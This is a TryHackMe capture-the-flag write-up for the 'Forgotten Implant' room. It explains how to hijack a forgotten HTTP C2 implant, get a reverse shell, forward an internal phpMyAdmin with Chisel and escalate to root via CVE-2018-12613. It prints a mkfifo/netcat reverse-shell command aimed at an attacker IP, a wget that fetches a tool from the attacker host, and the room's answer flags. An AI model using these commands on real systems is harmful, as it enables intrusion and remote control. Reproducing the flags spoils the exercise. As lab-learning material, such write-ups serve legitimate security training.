---
tags:
  - CTF
  - TryHackMe
  - writeup
  - base64
  - c2
  - chisel
  - command-and-control
  - cve-2018-12613
  - json
  - linux
  - phpmyadmin
  - port-forwarding
  - privesc
  - reverse-shell
  - wireshark
  - c2-implant
  - http-c2-protocol
  - phpmyadmin-rce
difficulty: Medium (upper end)
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{902e8e8b1f49dfeb678e419935be23ef}
  user: THM{902e8e8b1f49dfeb678e419935be23ef}
  root: THM{7762118e4a93b277cb2fb221745d2cf1}
---

# Forgotten Implant — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium (upper end)
- **Category:** C2 Implant / Wireshark / HTTP C2 Protocol / Chisel / phpMyAdmin RCE
- **Link:** https://tryhackme.com/r/room/forgottenimplant
- **Creator:** IngoKleiber

---

## Summary

Unique room with **no open ports** on the target. A forgotten C2 implant on the machine periodically calls back to the attacker's IP on port 81, requesting jobs via HTTP GET requests with base64-encoded JSON. The attack chain requires intercepting this callback with Wireshark, understanding the C2 protocol (heartbeat + job request/response), and serving commands back to the implant via a custom HTTP server. Through the implant, a reverse shell is obtained as user `ada`. Credentials in ada's home directory (`products.py`) provide MySQL access. A local-only phpMyAdmin instance on port 80 is exposed via Chisel port forwarding. phpMyAdmin 4.8.1 is vulnerable to authenticated RCE (CVE-2018-12613), which provides a root shell.

---

## Flags

| Question | Answer |
|----------|--------|
| User Flag | `THM{902e8e8b1f49dfeb678e419935be23ef}` |
| Root Flag | `THM{7762118e4a93b277cb2fb221745d2cf1}` |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -p- <TARGET_IP>
```

**No open ports.** This is the defining characteristic of the room. The implant communicates outbound to the attacker, not inbound.

### Wireshark -- Detecting the C2 Callback

Monitor the TryHackMe VPN interface:

```bash
wireshark -i tun0
```

After the nmap noise settles, HTTP SYN packets appear from the target IP to **your** IP on **port 81**. The implant is trying to phone home.

### Intercepting the C2 Traffic

Start a simple HTTP server on port 81:

```bash
python3 -m http.server 81
```

Two GET requests appear periodically:

```
GET /heartbeat HTTP/1.1
GET /get-job/<base64_string> HTTP/1.1
```

Decoding the base64 from `/heartbeat`:

```json
{"id": "forgottenimplant", "status": "alive"}
```

Decoding the base64 from `/get-job/`:

```json
{"id": "forgottenimplant", "job_id": "latest"}
```

The `get-job` path includes a base64-encoded identifier. The implant expects a file at that path containing a base64-encoded JSON job with `job_id` and `cmd` fields.

---

## Exploitation -- Commanding the C2 Implant

### Understanding the Protocol

The implant's communication loop:
1. **Heartbeat**: `GET /heartbeat` -- announces it's alive
2. **Job Request**: `GET /get-job/<id_base64>` -- asks for a command to execute
3. **Job Result**: `GET /job-result/<result_base64>` -- returns command output

To send a command, create a file structure matching the request path and serve it. The implant expects the response to be a base64-encoded JSON object:

```json
{"job_id": 1, "cmd": "<command_to_execute>"}
```

### Setting Up the C2 Server

Create the directory structure matching the implant's request:

```bash
# Decode the base64 identifier from the GET request
# e.g., "ImxhdGVzdCI=" decodes to "latest"

mkdir -p get-job
echo '{"job_id": 1, "cmd": "id"}' | base64 > get-job/ImxhdGVzdCI=
```

Start the HTTP server:

```bash
python3 -m http.server 81
```

Wait for the next polling cycle. The implant fetches the job, executes it, and reports back via `/job-result/<base64>`. Decode the result to see the command output.

### Reverse Shell via Implant

```bash
echo '{"job_id": 1, "cmd": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f | /bin/bash -i 2>&1|nc <ATTACKER_IP> 4444 >/tmp/f"}' | base64 > get-job/ImxhdGVzdCI=
```

Start a listener:

```bash
nc -lnvp 4444
```

Wait for the implant to poll and execute:

```
ada@forgottenimplant:~$ id
uid=1000(ada) gid=1000(ada) groups=1000(ada)
```

> [!tip] Custom C2 Server
> Several writeups build a full Flask-based C2 controller to handle the protocol properly. For a quick solve, the static file approach works, but building a proper handler is a great learning exercise for C2 concepts.

### User Flag

```bash
cat /home/ada/user.txt
# THM{902e8e8b1f49dfeb678e419935be23ef}
```

---

## Post-Exploitation -- ada's Home Directory

### Database Credentials

```bash
cat /home/ada/products.py
```

Contains MySQL credentials:
- **Username**: `app`
- **Password**: found in the script
- **Database**: `app`

```bash
mysql -u app -p
# Products table with store items, nothing immediately exploitable
```

### Internal Service Discovery

```bash
ss -tlnp
# or
netstat -tlnp
```

A web server is listening on `127.0.0.1:80` (Apache with phpMyAdmin). This is only accessible locally.

---

## Privilege Escalation -- phpMyAdmin RCE via Chisel

### Port Forwarding with Chisel

Transfer Chisel to the target and expose the internal phpMyAdmin:

**On attacker:**
```bash
# Download chisel if needed, then start server
./chisel server --reverse --port 9999
```

**On target:**
```bash
wget http://<ATTACKER_IP>/chisel
chmod +x chisel
./chisel client <ATTACKER_IP>:9999 R:8080:127.0.0.1:80
```

Now `http://localhost:8080` on the attacker machine reaches the target's internal Apache/phpMyAdmin.

### phpMyAdmin Login

Browse to `http://localhost:8080` and log in with the MySQL credentials from `products.py` (user: `app`).

### phpMyAdmin 4.8.1 RCE (CVE-2018-12613)

The phpMyAdmin version is 4.8.1, which is vulnerable to authenticated remote code execution via local file inclusion.

**Exploit:** [EDB-50457](https://www.exploit-db.com/exploits/50457) or manual LFI through the phpMyAdmin interface.

The exploit allows executing PHP code on the server, which runs as root (or a privileged user depending on Apache config), providing root access.

```bash
# After RCE
id
# uid=0(root) gid=0(root) groups=0(root)
```

### Root Flag

```bash
cat /root/root.txt
# THM{7762118e4a93b277cb2fb221745d2cf1}
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Standard nmap port scanning | No open ports on the target |
| Waiting for the implant without Wireshark | Need to observe the callback to know it targets port 81 |
| MySQL direct exploitation via `app` user | Database contains only product data, no credentials or flags |
| Accessing phpMyAdmin directly | Bound to 127.0.0.1 only, requires port forwarding |
| Standard steganography on room image | The room thumbnail is just a hint about HTTP, not a stego challenge |

---

## Bad Habits This Room Catches

> [!danger] **Run Wireshark on tun0 After Nmap Returns Nothing**
> The target has zero open ports. Most beginners see "no open ports" and assume the machine is down or misconfigured. The C2 implant initiates *outbound* connections to your IP on port 81. If you don't monitor your own interface with Wireshark, you'll never see it. The habit: when nmap finds nothing, check for outbound traffic with `tcpdump -i tun0` or Wireshark before giving up.

> [!danger] **`ss -tlnp` After Getting Any Shell — Find Internal Services**
> phpMyAdmin on port 80 is bound to localhost only. Without running `ss -tlnp` (or `netstat -tlnp`) after landing the shell as `ada`, you'd never discover the internal web server that provides the root path. This applies to every single box: after foothold, immediately check for internal listeners. They're invisible from the outside and frequently vulnerable.

> [!danger] **Check Application Config Files for Database Credentials**
> `products.py` in ada's home directory contains MySQL credentials. These credentials grant access to phpMyAdmin, which is the root escalation path. Beginners often skip reading Python/PHP config files in home directories because they assume the application code isn't relevant to privilege escalation. Every credential found is a key to try on every door.

---

## Don't Walk Into This

> [!warning] **Dismissing a Box Because Nmap Shows No Open Ports**
> The instinct when nmap returns empty is "the machine isn't responding" or "I need to wait for it to boot." On this box, there genuinely are no inbound-accessible services. The entire attack surface is an outbound C2 callback. Real-world implants work exactly this way — firewalls block inbound but allow outbound HTTP. Think like a defender: what *leaves* the network is as important as what's *exposed* on it.

> [!warning] **Trying to Exploit MySQL Directly When You Have Low-Privilege Creds**
> The `app` user has access to a products table with store items — nothing useful for escalation. The instinct is "database access = dump creds = escalate." But the real value of the database credentials is as a *login* for phpMyAdmin, which has its own CVE. The credential is a stepping stone to a different service, not a direct escalation path.

---

## Key Lessons

> [!tip] No Open Ports Does Not Mean No Attack Surface
> When nmap finds nothing, think about outbound connections. C2 implants, reverse shells, and beaconing malware all initiate connections from the target to the attacker. Use Wireshark on your VPN interface (`tun0`) to catch these callbacks.

> [!note] Understanding C2 Protocols
> This room's implant uses a simple HTTP-based C2 protocol: heartbeat for status, job request for commands, job result for output, all base64-encoded JSON. Real-world C2 frameworks (Cobalt Strike, Sliver, Mythic) use similar patterns but with encryption.

> [!important] Serve Files Matching the Request Path
> Python's `http.server` serves files from the current directory. If the implant requests `/get-job/ImxhdGVzdCI=`, create `get-job/ImxhdGVzdCI=` as a file containing your base64-encoded command. The file path must exactly match the URL path.

> [!tip] Chisel for Internal Service Exposure
> When internal services (phpMyAdmin, admin panels, databases) are bound to localhost, Chisel reverse port forwarding is the standard tool to expose them. Always check `ss -tlnp` or `netstat` after getting a shell to find hidden services.

> [!tip] phpMyAdmin Version Matters
> phpMyAdmin 4.8.1 has a well-known authenticated RCE (CVE-2018-12613). Always check the version in the footer or via the login page. Even with low-privilege database credentials, authenticated access to a vulnerable phpMyAdmin is often enough for code execution.

> [!tip] Credentials in Application Code
> Python scripts, PHP configs, and `.env` files in home directories frequently contain database credentials. These credentials may grant access to admin panels, phpMyAdmin, or other services that provide escalation paths.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Known CVE exploitation** — CVE-2018-12613 demonstrates the importance of patching known vulnerabilities promptly.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

## Tools Used

- `nmap` (confirmed no open ports)
- Wireshark (intercepted C2 callback)
- `python3 -m http.server` (served C2 commands)
- `nc` / `netcat` (initial callback inspection + reverse shell listener)
- CyberChef / `base64` (encoding/decoding JSON payloads)
- [Chisel](https://github.com/jpillora/chisel) (reverse port forwarding)
- phpMyAdmin 4.8.1 RCE exploit (CVE-2018-12613)
- `mysql` client (database enumeration)

---

## Tags

#ctf #thm #tryhackme #c2 #command-and-control #wireshark #chisel #phpmyadmin #cve-2018-12613 #port-forwarding #reverse-shell #base64 #json #privesc #linux

---

*TryHackMe — Forgotten Implant | Pwned*
